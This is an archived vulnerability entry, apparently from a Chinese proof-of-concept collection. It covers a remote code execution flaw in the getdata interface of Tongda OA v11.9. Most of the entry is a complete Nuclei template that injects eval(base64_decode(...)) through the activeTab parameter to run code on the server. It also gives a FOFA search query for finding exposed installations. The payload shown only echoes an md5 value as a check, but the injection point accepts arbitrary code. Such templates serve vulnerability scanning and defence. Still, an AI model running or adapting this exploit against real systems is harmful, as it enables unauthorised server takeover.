---
title: 'tongda-getdata-rce: Tongda OA v11.9 getadata - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: tongda2000
product: Tongda OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-getdata-rce.yaml
biupoc_url: https://poc.biu.life/ti/QnNoGFGoELQ0cBaRqI3xhl8f4QRw09iCMb8IwBWmc1tG51uMTO6wU39OnxYWrb7RfI5DlDn_ssqFybK71uD3FUHOzUMIDi-rJZjApxkdyqywEAb9eg
references:
- https://github.com/RCEraser/cve/blob/main/tongda.md
- https://stack.chaitin.com/poc/detail/987
- https://cn-sec.com/archives/1791616.html
- https://zhuanlan.zhihu.com/p/635533869
- https://github.com/SleepingBag945/dddd/releases
- https://www.greynoise.io/resources/noiseletter-june-2025
- https://mygit.osfipin.com/release/121573780
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
---

# tongda-getdata-rce: Tongda OA v11.9 getadata - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QnNoGFGoELQ0cBaRqI3xhl8f4QRw09iCMb8IwBWmc1tG51uMTO6wU39OnxYWrb7RfI5DlDn_ssqFybK71uD3FUHOzUMIDi-rJZjApxkdyqywEAb9eg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Tongda OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an arbitrary command execution vulnerability in the getdata interface of Tongda OA v11.9. An attacker can execute arbitrary commands on the server to control server permissions through the vulnerability.

## PoC

```yaml
id: tongda-getdata-rce

info:
  name: Tongda OA v11.9 getadata - Remote Code Execution
  author: SleepingBag945
  severity: critical
  description: |
    There is an arbitrary command execution vulnerability in the getdata interface of Tongda OA v11.9. An attacker can execute arbitrary commands on the server to control server permissions through the vulnerability.
  reference:
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.9%20getdata%20%E4%BB%BB%E6%84%8F%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
  classification:
    cpe: cpe:2.3:a:tongda2000:office_anywhere:*:*:*:*:*:*:*:*
    cwe-id: CWE-78,CWE-95
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="TDXK-通达OA"
    product: office_anywhere
    vendor: tongda2000
  tags: tongda,rce,vuln

variables:
  num: '999999999'
  payload: "echo md5({{num}});"

http:
  - method: GET
    path:
      - "{{BaseURL}}/general/appbuilder/web/portal/gateway/getdata?activeTab=%E5%27%19,1%3D%3Eeval(base64_decode(%22{{base64(payload)}}%22)))%3B/*&id=19&module=Carouselimage"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '{{md5(num)}}'
          - 'pagelimit'
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100c15a5d0a00725b131bab1cc479481578cf3c7c10e1b7687065b89cf117b9e9a8022055417f989b2b17c15b6640c61444ba613c2a30f8fbb8be16f27205ca9a42e886:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_tongda-getdata-rce-tongda-oa-v11-9-getadata-remote-code-execution.yaml`](../../pocs/2025/2025_tongda-getdata-rce-tongda-oa-v11-9-getadata-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-getdata-rce.yaml
- https://github.com/RCEraser/cve/blob/main/tongda.md
- https://stack.chaitin.com/poc/detail/987
- https://cn-sec.com/archives/1791616.html
- https://zhuanlan.zhihu.com/p/635533869
- https://github.com/SleepingBag945/dddd/releases
- https://www.greynoise.io/resources/noiseletter-june-2025
- https://mygit.osfipin.com/release/121573780
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
